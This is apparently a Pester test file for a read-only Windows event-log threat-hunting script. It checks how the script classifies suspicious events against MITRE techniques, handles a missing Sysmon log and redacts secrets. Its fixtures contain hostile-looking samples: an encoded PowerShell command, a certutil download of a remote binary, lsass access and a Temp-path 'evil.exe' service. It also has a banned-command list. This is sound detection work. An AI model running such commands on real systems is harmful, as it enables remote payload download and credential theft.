BeforeAll {
    if (-not (Get-Command -Name Get-WinEvent -ErrorAction SilentlyContinue)) {
        function Get-WinEvent { param($FilterHashtable, $MaxEvents) throw 'Get-WinEvent is not available' }
    }
    $script:EventHuntScript = (Resolve-Path (Join-Path $PSScriptRoot '..\EventHunt.ps1')).Path
    $script:ThreatHuntScript = (Resolve-Path (Join-Path $PSScriptRoot '..\ThreatHunt.ps1')).Path
    . $script:EventHuntScript
}

Describe 'Suspicious event classification' {
    It 'flags encoded PowerShell, a LOLBin, lsass access, and a new user' {
        $encoded = Get-SuspiciousEventFinding ([pscustomobject]@{
            Id = 4688; LogName = 'Security'; TimeCreated = [datetime]'2026-01-01T00:00:00Z'
            Message = 'powershell.exe -encodedcommand SQBuAHYA password=hunter2'
        })
        $encoded.Severity | Should -Be 'High'
        $encoded.MitreTechnique | Should -Be 'T1059.001'
        $encoded.Detail | Should -Not -Match 'hunter2'
        $encoded.Detail | Should -Match '<redacted>'

        $lol = Get-SuspiciousEventFinding ([pscustomobject]@{
            Id = 1; LogName = 'Microsoft-Windows-Sysmon/Operational'; TimeCreated = [datetime]'2026-01-01T00:00:00Z'
            Message = 'certutil.exe -urlcache -split -f http://example.invalid/a.bin'
        })
        $lol.MitreTechnique | Should -Be 'T1105'

        $lsass = Get-SuspiciousEventFinding ([pscustomobject]@{
            Id = 10; LogName = 'Microsoft-Windows-Sysmon/Operational'; Message = 'TargetImage: C:\Windows\System32\lsass.exe'
        })
        $lsass.Severity | Should -Be 'High'
        $lsass.MitreTechnique | Should -Be 'T1003.001'

        $user = Get-SuspiciousEventFinding ([pscustomobject]@{ Id = 4720; LogName = 'Security'; Message = 'A user account was created' })
        $user.MitreTechnique | Should -Be 'T1136.001'
    }

    It 'flags a user-writable service and ignores a benign process' {
        $svc = Get-SuspiciousEventFinding ([pscustomobject]@{
            Id = 7045; LogName = 'System'; Message = 'Service File Name: C:\Users\example\AppData\Local\Temp\evil.exe'
        })
        $svc.Severity | Should -Be 'Medium'
        $svc.Detail | Should -Match '<user>'
        $svc.Detail | Should -Not -Match 'example'
        $benign = Get-SuspiciousEventFinding ([pscustomobject]@{
            Id = 4688; LogName = 'Security'; Message = 'C:\Windows\System32\notepad.exe readme.txt'
        })
        $benign | Should -BeNullOrEmpty
        $below = Get-SuspiciousEventFinding ([pscustomobject]@{ Id = 4625; LogName = 'Security'; Message = 'failed logon' })
        $below | Should -BeNullOrEmpty
    }

    It 'reads a command line stored on an event property' {
        $prop = [pscustomobject]@{ Value = 'powershell.exe -enc AA==' }
        $hit = Get-SuspiciousEventFinding ([pscustomobject]@{
            Id = 4104; LogName = 'Microsoft-Windows-PowerShell/Operational'; Message = ''; Properties = @($prop)
        })
        $hit.Severity | Should -Be 'High'
    }
}

Describe 'Retrospective log query' {
    It 'skips a missing Sysmon log and still reports Security and System findings' {
        $script:Seen = @()
        Mock Get-WinEvent {
            param($FilterHashtable, $MaxEvents)
            $script:Seen += [pscustomobject]@{ Log = [string]$FilterHashtable.LogName; Start = $FilterHashtable.StartTime; Max = $MaxEvents }
            if ($FilterHashtable.LogName -eq 'Microsoft-Windows-Sysmon/Operational') {
                throw 'The specified channel could not be found.'
            }
            if ($FilterHashtable.LogName -eq 'Security') {
                return @(
                    [pscustomobject]@{ Id = 4688; LogName = 'Security'; TimeCreated = (Get-Date); Message = 'powershell.exe -encodedcommand SQBuAHYA' },
                    [pscustomobject]@{ Id = 4625; LogName = 'Security'; TimeCreated = (Get-Date); Message = 'failed' },
                    [pscustomobject]@{ Id = 4625; LogName = 'Security'; TimeCreated = (Get-Date); Message = 'failed' },
                    [pscustomobject]@{ Id = 4625; LogName = 'Security'; TimeCreated = (Get-Date); Message = 'failed' }
                )
            }
            if ($FilterHashtable.LogName -eq 'System') {
                return @([pscustomobject]@{ Id = 7045; LogName = 'System'; TimeCreated = (Get-Date); Message = 'C:\Users\Public\AppData\svc.exe' })
            }
            throw 'No events were found that match the specified selection criteria.'
        }
        $out = Join-Path $TestDrive 'events'
        $result = @(Invoke-EventHuntMain -OutDir $out -EventLookbackHours 6 -MaxEventsPerLog 25 -FailedLogonThreshold 3)
        $note = @($result | Where-Object Item -eq 'Microsoft-Windows-Sysmon/Operational')[0]
        $note.Severity | Should -Be 'Info'
        $note.Detail | Should -Match 'Sysmon'
        $note.Detail | Should -Match 'skipped'
        $note.Detail | Should -Match 'Nothing was changed'
        @($result | Where-Object Detail -Match 'Encoded PowerShell').Count | Should -Be 1
        @($result | Where-Object Item -eq 'Security 4625').Count | Should -Be 1
        @($result | Where-Object Severity -eq 'Medium' | Where-Object Detail -Match 'user-writable|User-writable|Service path').Count | Should -BeGreaterThan 0
        $summary = Get-Content -LiteralPath (Join-Path $out 'summary.json') -Raw | ConvertFrom-Json
        $summary.SysmonStatus | Should -Be 'skipped'
        $summary.LookbackHours | Should -Be 6
        $summary.ReadOnly | Should -BeTrue
        $sysmonCall = @($script:Seen | Where-Object Log -eq 'Microsoft-Windows-Sysmon/Operational')[0]
        $sysmonCall.Max | Should -Be 25
        $sysmonCall.Start | Should -BeGreaterThan (Get-Date).AddHours(-6).AddMinutes(-2)
        $sysmonCall.Start | Should -BeLessThan (Get-Date).AddHours(-6).AddMinutes(2)
        @($script:Seen.Log) | Should -Contain 'Windows PowerShell'
    }

    It 'does not call Get-WinEvent when the cmdlet is unavailable' {
        Mock Test-WinEventAvailable { return $false }
        Mock Get-WinEvent { throw 'should not be called' }
        $out = Join-Path $TestDrive 'no-winevent'
        $result = @(Invoke-EventHuntMain -OutDir $out -EventLookbackHours 1)
        $result[0].Detail | Should -Match 'Get-WinEvent is not available'
        Should -Invoke Get-WinEvent -Times 0
        $summary = Get-Content -LiteralPath (Join-Path $out 'summary.json') -Raw | ConvertFrom-Json
        $summary.SysmonStatus | Should -Be 'unavailable'
    }
}

Describe 'EventHunt stays read-only and opt-in' {
    It 'has no destructive or network commands and is wired behind IncludeEvents' {
        $source = [IO.File]::ReadAllText($script:EventHuntScript)
        foreach ($banned in @('Remove-Item', 'Stop-Process', 'Invoke-WebRequest', 'Invoke-RestMethod', 'Invoke-Expression')) {
            $source | Should -Not -Match $banned
        }
        $threat = [IO.File]::ReadAllText($script:ThreatHuntScript)
        $threat | Should -Match '\[switch\]\$IncludeEvents'
        $threat | Should -Match '\[int\]\$EventLookbackHours = 24'
        $threat | Should -Match 'if \(\$IncludeEvents\)'
        $threat | Should -Match 'EventHunt\.ps1'
        $readme = [IO.File]::ReadAllText((Join-Path (Split-Path (Split-Path $script:EventHuntScript -Parent) -Parent) 'README.md'))
        $readme | Should -Match '## Retrospective event logs'
        $readme | Should -Match '-EventLookbackHours'
    }
}
